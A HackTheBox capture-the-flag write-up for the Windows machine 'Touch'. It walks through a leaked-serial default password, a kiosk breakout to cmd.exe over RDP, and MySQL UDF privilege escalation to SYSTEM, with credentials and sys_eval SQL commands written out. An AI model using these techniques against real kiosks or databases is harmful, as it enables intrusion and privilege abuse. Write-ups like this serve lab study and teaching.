---
title: "HackTheBox — Touch"
machine: "Touch"
image: /machines/touch.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Windows"
season: "Season 12"
points: 20
date: "2026-10-03"
tags: ["windows", "kiosk", "rdp", "mysql", "udf", "privilege-escalation"]
summary: "A 'Nexion DeviceHub' kiosk: the status API leaks the device serial (the default password), the dashboard hands over RDP creds, a kiosk breakout drops a shell, and MySQL root creds on disk turn File_priv into SYSTEM via a UDF."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Touch"
downloads:
  - label: "Touch — checklist & MySQL UDF helper"
    description: "Exact device serial, RDP/MySQL credentials, kiosk breakout and sys_eval UDF commands."
    filename: "touch-scripts.zip"
    url: "/writeups/touch/touch-scripts.zip"
    size: 1432
    files:
      - "touch-scripts/README.md"
      - "touch-scripts/sys_eval.sql"
---

## Overview

```
/api/status leaks the device serial → serial = default password → dashboard →
RDP creds → kiosk breakout on RDP (Ctrl+O → cmd.exe) → user →
local MySQL root creds on disk → File_priv → UDF (lib_mysqludf_sys) → SYSTEM
```

A "Nexion DeviceHub" kiosk (HTB Airways). The login password defaults to the device serial,
which the status API leaks; the dashboard then hands you RDP credentials; a classic kiosk
breakout drops you to a shell; and MySQL root creds left on disk turn `File_priv` into SYSTEM
via a UDF.

## 1. Recon

```
135/tcp   msrpc
3389/tcp  RDP
5985/tcp  WinRM
8443/tcp  HTTP — the app (Microsoft-HTTPAPI/2.0)
```

> Note: `8443` is **plain HTTP** despite the name. macOS LibreSSL fails the TLS handshake — use `http://`.

## 2. Web (8443)

- `/` → 302 `/login` (a single `password` field, no username).
- `/api/status` → `{"device":"Nexion DeviceHub DH-100","serial":"NX-DH-2024-B7042", ...}` → **serial = default password**.
- `POST /login password=NX-DH-2024-B7042` → 302 `/dashboard` (cookie `nxsession`).
- The dashboard exposes Scanner/Printer credentials (`Username=KioskUser` / `Password=K!0sk2026#`)
  and endpoints `/api/scanner/power`, `/api/printer/power`, `/api/scan`, `/api/scanner/test-image`.

## 3. Foothold — kiosk breakout via RDP

- RDP (3389) on `10.129.140.202` as `KioskUser` / `K!0sk2026#` (WinRM rejects this account — RDP only).
- The HTB Airways kiosk reaches a **DOCUMENTS** step (passport scan).
- **Power off the scanner** from the dashboard
  (`POST /api/scanner/power {"powered":false}` with the `nxsession` cookie) → the kiosk throws
  error **SCN-ERR-4092** with a support link.
- Click the link → it opens a local WebView/browser → **`Ctrl+O`** (Open-file dialog) → type
  **`cmd.exe`** → shell as `kiosk-042\kioskuser` → **user flag**.

## 4. Privilege escalation — MySQL UDF → SYSTEM

- `netstat -ano | findstr :3306` → local MySQL 3306; `mysql.exe` under `C:\MySQL\bin`.
- `kiosk_app` / `K!0sk_R3pl1ca#DB` (in `...\backend\src\database\index.ts`) has only `ALL` on
  `htb_airways`, **no FILE**.
- **MySQL root creds** sit in `C:\ProgramData\HTB Airways\refresh-dates.bat`:
  `root` / `HTB@irw4ys_DB!2026` (a maintenance `.bat` left beside the backend's `db-config.ini`).
- root has `File_priv=Y`; `plugin_dir = C:\MySQL\lib\plugin\`.
- Drop `lib_mysqludf_sys_64.dll` (from Metasploit) into `plugin_dir`, then:
  ```sql
  CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys_64.dll';
  SELECT sys_eval('whoami');                                   -- nt authority\system
  SELECT sys_eval('type C:\Users\Administrator\Desktop\root.txt');  -- root flag
  ```
- Cleanup: `DROP FUNCTION sys_eval` and remove the DLL from `plugin_dir`.

## Lessons

- Exact flag paths: `C:\Users\kiosk-042\Desktop\user.txt` and `C:\Users\Administrator\Desktop\root.txt`. The flag strings themselves were not archived in local notes.
- Default-credential patterns are often *derived* from leaked device metadata (here, serial → password).
- Kiosk breakouts love file dialogs: `Ctrl+O`/`Ctrl+S` → type an executable path → shell.
- Service source on disk (`index.ts`, `.bat`, `.ini`) frequently leaks DB creds — enumerate app directories.
- MySQL `File_priv` + writable `plugin_dir` = SYSTEM via a `sys_eval` UDF.

## Notes (macOS infra)

- `8443` is plain HTTP (LibreSSL fails TLS) — use `http://`.
- No RDP clipboard and egress was filtered (4444 blocked), so I drove the root phase through a
  tiny HTTP polling agent instead of a classic reverse shell.

## References

- 0xOGH (Medium) writeup (chain reference).
